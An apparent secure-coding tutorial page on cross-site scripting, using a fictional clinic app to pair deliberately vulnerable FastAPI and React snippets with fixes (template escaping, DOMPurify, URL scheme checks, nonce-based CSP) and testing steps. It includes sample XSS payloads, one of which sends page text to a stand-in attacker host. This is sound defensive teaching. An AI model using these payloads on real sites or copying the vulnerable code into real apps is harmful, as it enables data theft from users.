---
title: Cross-site scripting (XSS)
description: Reflected, stored and DOM-based XSS explained with FastAPI and React examples, plus DOMPurify, safe links and a nonce-based Content Security Policy in Next.js.
sidebar:
  order: 2
---

Cross-site scripting lets an attacker run their JavaScript inside your app, in your users' browsers, with your users' permissions. This page walks through the three kinds of XSS in ClinicLite, the React patterns that cause them, and the layered fix: encoding, sanitizing and a Content Security Policy.

:::caution[Only test what you own]
Everything on this page is for systems you own or have written permission to test. Testing someone
else's system without permission is illegal in most countries.
:::

## Why it matters

Think of a clinic noticeboard where anyone can pin a note. Most people pin "Flu shots on Friday". But someone pins a note that says "Staff: hand your keys to whoever reads this aloud." If staff were trained to obey anything on the board, that note would be a disaster. The board itself is trusted, so everything on it inherits that trust.

[**Cross-site scripting (XSS)**](/start-here/glossary/#cross-site-scripting-xss) is the web version. Your page is the trusted board. If an attacker can get their text onto your page *as code*, the browser runs it as if you wrote it. That script can read the patient's messages, call your API as the logged-in clinician, or show a fake "session expired, re-enter password" box. Because it runs on your [**origin**](/start-here/glossary/#origin), the [**same-origin policy**](/start-here/glossary/#same-origin-policy) that normally protects users does not help at all.

In the OWASP Top 10 (2021), XSS was folded into *A03:2021 Injection*. Its weakness id is CWE-79 (improper neutralization of input during web page generation). It is injection, just with HTML and JavaScript as the interpreter.

## How it works

The browser parses your page and treats some parts as data (text) and some as code (tags, attributes, scripts, `javascript:` URLs). XSS happens when user-controlled text lands in a code position. The three kinds differ only in *how the text gets there*.

```text
 REFLECTED          attacker link --> server echoes ?q=<script> --> victim's browser runs it
 STORED             attacker saves note --> DB --> every viewer's page includes it --> runs
 DOM-BASED          attacker link #frag --> client JS reads it --> writes to innerHTML --> runs
                    (server never sees the payload)

 +----------+  1. crafted link/note   +------------------+
 | attacker | ----------------------> |  ClinicLite page |
 +----------+                         +------------------+
                                               | 2. page renders attacker text as code
                                               v
                                     +--------------------+  3. fetch("/api/messages")
                                     | victim's browser   | ----> with victim's cookies
                                     +--------------------+
```

- Reflected XSS: the payload is in the request (often a URL) and the server reflects it straight back into HTML. The attacker has to get the victim to click a link.
- Stored XSS: the payload is saved, for example in a patient's "reason for visit" field, and served to everyone who views it. In a clinic app, that means clinicians, who have the most access.
- [**DOM-based XSS**](/start-here/glossary/#dom-based-xss): the bug is entirely in browser JavaScript, which reads something like `location.hash` and writes it into the page unsafely.

The main defense is [**output encoding**](/start-here/glossary/#output-encoding): converting characters like `<` and `"` into harmless forms such as `&lt;` and `&quot;` for the exact context (HTML body, attribute, URL, JavaScript) where they land. React does this for you whenever you write `{value}` in JSX. That is why most XSS in React apps comes from the few places where you step outside JSX.

When you genuinely need to render user-supplied HTML (rich-text clinical notes, say), encoding would break it. Then you need [**sanitization**](/start-here/glossary/#sanitization): parsing the HTML and keeping only an allow-list of safe tags and attributes.

Finally, a [**Content Security Policy (CSP)**](/start-here/glossary/#content-security-policy-csp) is a response header that tells the browser which scripts are allowed to run. A strict CSP is [**defense in depth**](/start-here/glossary/#defense-in-depth): if a bug slips through, the injected script is blocked.

## A worked example

### Reflected XSS in a FastAPI page

ClinicLite's public "find a clinic" page is rendered by FastAPI.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```python
# VULNERABLE
from fastapi import FastAPI
from fastapi.responses import HTMLResponse

app = FastAPI()

@app.get("/clinics", response_class=HTMLResponse)
def find_clinics(q: str = ""):
    return f"<h1>Results for {q}</h1><p>No clinics found.</p>"
```

A link to `/clinics?q=<img src=x onerror=alert(document.domain)>` runs the attacker's code. The fix is to let a template engine encode for you. Jinja2 with autoescaping does this, and FastAPI's `Jinja2Templates` enables it for `.html` templates.

```python
# FIXED
from fastapi import Request
from fastapi.templating import Jinja2Templates

templates = Jinja2Templates(directory="templates")

@app.get("/clinics", response_class=HTMLResponse)
def find_clinics(request: Request, q: str = ""):
    # templates/clinics.html contains: <h1>Results for {{ q }}</h1>
    return templates.TemplateResponse(request, "clinics.html", {"q": q})
```

If you ever need plain escaping in Python, `html.escape(q, quote=True)` is the standard library tool.

### Stored XSS with dangerouslySetInnerHTML

Clinicians write visit notes in a rich-text editor, and the patient portal shows them.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```tsx
// VULNERABLE
export function VisitNote({ note }: { note: { html: string; author: string } }) {
  return (
    <article>
      <p>From {note.author}</p>
      <div dangerouslySetInnerHTML={{ __html: note.html }} />
    </article>
  );
}
```

React named the prop `dangerouslySetInnerHTML` for a reason: it skips all encoding. Anyone who can write a note (or tamper with the API that stores it) can store `<img src=x onerror="fetch('https://attacker.example/?c='+document.body.innerText)">`.

```tsx
// FIXED
import DOMPurify from "isomorphic-dompurify";

export function VisitNote({ note }: { note: { html: string; author: string } }) {
  const clean = DOMPurify.sanitize(note.html, {
    ALLOWED_TAGS: ["p", "br", "strong", "em", "ul", "ol", "li", "h3", "a"],
    ALLOWED_ATTR: ["href"],
  });
  return (
    <article>
      <p>From {note.author}</p>
      <div dangerouslySetInnerHTML={{ __html: clean }} />
    </article>
  );
}
```

DOMPurify is a widely used HTML sanitizer. The `isomorphic-dompurify` package wraps it so it works in Next.js server components as well as in the browser. Sanitize when rendering, not only when saving, so old records and records written by other services are covered too.

### Links with javascript: URLs

Patients can add a "my pharmacy website" link to their profile.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```tsx
// VULNERABLE
<a href={profile.pharmacyUrl}>Pharmacy website</a>
```

JSX encodes the *value*, but the browser still honours the *scheme*. A value of `javascript:fetch('/api/me').then(...)` runs when a clinician clicks it. Recent React versions warn about or block `javascript:` URLs, but do not rely on that; check the scheme yourself.

```tsx
// FIXED
function safeHttpUrl(raw: string): string | undefined {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : undefined;
  } catch {
    return undefined;
  }
}

const href = safeHttpUrl(profile.pharmacyUrl);
{href ? <a href={href} rel="noopener noreferrer" target="_blank">Pharmacy website</a> : null}
```

Validate the URL on the FastAPI side as well (Pydantic's `HttpUrl` type is a good start), so bad data never gets stored.

### DOM-based XSS

A "welcome" banner reads the patient's name from the URL fragment after onboarding.

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```ts
// VULNERABLE
const name = decodeURIComponent(location.hash.slice(1));
document.getElementById("welcome")!.innerHTML = `Welcome, ${name}!`;
```

```ts
// FIXED
const name = decodeURIComponent(location.hash.slice(1));
document.getElementById("welcome")!.textContent = `Welcome, ${name}!`;
```

`textContent` always treats the value as text. In React, just render `{name}`; reaching for `innerHTML`, `outerHTML`, `insertAdjacentHTML` or `document.write` is the warning sign.

### A nonce-based CSP in Next.js middleware

A [**nonce**](/start-here/glossary/#nonce) is a random value generated fresh for each response. The CSP header says "only run scripts carrying this nonce", and your own script tags carry it. An injected script cannot guess it.

```ts
// FIXED
// middleware.ts (named proxy.ts in Next.js 16 and later)
import { NextRequest, NextResponse } from "next/server";

export function middleware(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString("base64");
  const csp = [
    "default-src 'self'",
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self' blob: data:",
    "connect-src 'self' https://api.cliniclite.example",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ].join("; ");

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set("x-nonce", nonce);
  requestHeaders.set("Content-Security-Policy", csp);

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set("Content-Security-Policy", csp);
  return response;
}

export const config = {
  matcher: [{ source: "/((?!api|_next/static|_next/image|favicon.ico).*)" }],
};
```

Next.js reads the nonce from the request's CSP header and adds it to the framework's own script tags. Pages using nonces must be rendered dynamically, because each response needs a new nonce. Your own `<Script>` tags can read the value with `(await headers()).get("x-nonce")`. Roll out with `Content-Security-Policy-Report-Only` first, so violations are reported without breaking anything.

### How to test for it

1. *Map every sink.* Search the codebase for `dangerouslySetInnerHTML`, `innerHTML`, `href={`, `document.write` and `HTMLResponse`. Each hit is a place to check by hand. A [secure code review](/sdlc/secure-code-review/) checklist should include them.
2. *Use a canary.* Put a harmless but recognisable string like `xss"'<i>canary</i>` into every field your local app stores. Then view every page that shows it. If you see italic text instead of literal `<i>`, the field is rendered as HTML.
3. *Try event-handler payloads.* `<img src=x onerror=alert(1)>` and `<svg onload=alert(1)>` slip past naive filters that only look for `<script>`.
4. *Check the CSP.* Open devtools, look at the response headers, and watch the console for CSP violations. Paste your policy into a CSP evaluator to spot `'unsafe-inline'` or wildcards.
5. *Automate a regression test.* A Playwright test can store a payload and fail if a dialog appears:

```ts
// tests/xss.spec.ts
import { test, expect } from "@playwright/test";

test("visit note does not execute stored HTML", async ({ page }) => {
  let dialogFired = false;
  page.on("dialog", async (d) => { dialogFired = true; await d.dismiss(); });
  await page.goto("http://localhost:3000/notes/seeded-xss-note");
  await expect(page.getByText("From Dr. Test")).toBeVisible();
  expect(dialogFired).toBe(false);
});
```

## Common mistakes

- *Assuming React makes XSS impossible.* JSX encoding covers text and attribute values, not `dangerouslySetInnerHTML`, `href` schemes, or direct DOM calls in effects and refs.
- *Sanitizing with a regex.* Stripping `<script>` misses event handlers, SVG, odd encodings and parser quirks. Use a maintained sanitizer like DOMPurify.
- *Sanitizing once, on input.* Data reaches the page from many paths, including imports and other services. Encode or sanitize at output, where you know the context.
- *A CSP with `'unsafe-inline'`.* It allows any inline script, which is exactly what most XSS payloads are. Use nonces with `'strict-dynamic'` instead.
- *Storing tokens where scripts can read them.* A [**token**](/start-here/glossary/#token) in `localStorage` is readable by any injected script. An [**HttpOnly**](/start-here/glossary/#httponly) [**cookie**](/start-here/glossary/#cookie) is not, though XSS can still act as the user. See [sessions, tokens and JWTs](/identity/sessions-tokens-jwt/).
- *Forgetting non-HTML outputs.* User data in emails, PDFs and LLM-generated summaries can also carry markup. Render model output as text; see [prompt injection](/ai/prompt-injection/).

## Try it yourself

1. Run OWASP Juice Shop locally with Docker and complete its "DOM XSS" and "Reflected XSS" challenges using only your local copy.
2. In a fresh Next.js app, build the vulnerable `VisitNote` component, store a payload in a local JSON file, and watch it fire. Then add DOMPurify and confirm the payload renders inertly.
3. Add the CSP middleware above in report-only mode, open the browser console, and see which of your own scripts would be blocked. Fix them, then switch to enforcing mode.
4. Try the PortSwigger Web Security Academy XSS labs, which cover reflected, stored and DOM-based variants.

## Key terms

- [**Cross-site scripting (XSS)**](/start-here/glossary/#cross-site-scripting-xss): attacker script running inside your page.
- [**DOM-based XSS**](/start-here/glossary/#dom-based-xss): XSS caused entirely by client-side JavaScript.
- [**Output encoding**](/start-here/glossary/#output-encoding): converting special characters so they display as text.
- [**Sanitization**](/start-here/glossary/#sanitization): removing everything but an allow-list of safe markup.
- [**Content Security Policy (CSP)**](/start-here/glossary/#content-security-policy-csp): a header telling the browser which scripts may run.
- [**Nonce**](/start-here/glossary/#nonce): a random value used once, here to mark trusted scripts.
- [**Origin**](/start-here/glossary/#origin): scheme, host and port that identify a website to the browser.
- [**Same-origin policy**](/start-here/glossary/#same-origin-policy): the browser rule keeping one origin's data from another.
- [**HttpOnly**](/start-here/glossary/#httponly): a cookie flag that hides the cookie from JavaScript.
- [**Defense in depth**](/start-here/glossary/#defense-in-depth): layering controls so one failure is not fatal.

## Go deeper

- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP DOM based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)
- [OWASP Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- [PortSwigger Web Security Academy: Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting)
- [MDN: Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [CWE-79: Cross-site scripting](https://cwe.mitre.org/data/definitions/79.html)
- [Next.js documentation](https://nextjs.org/docs)
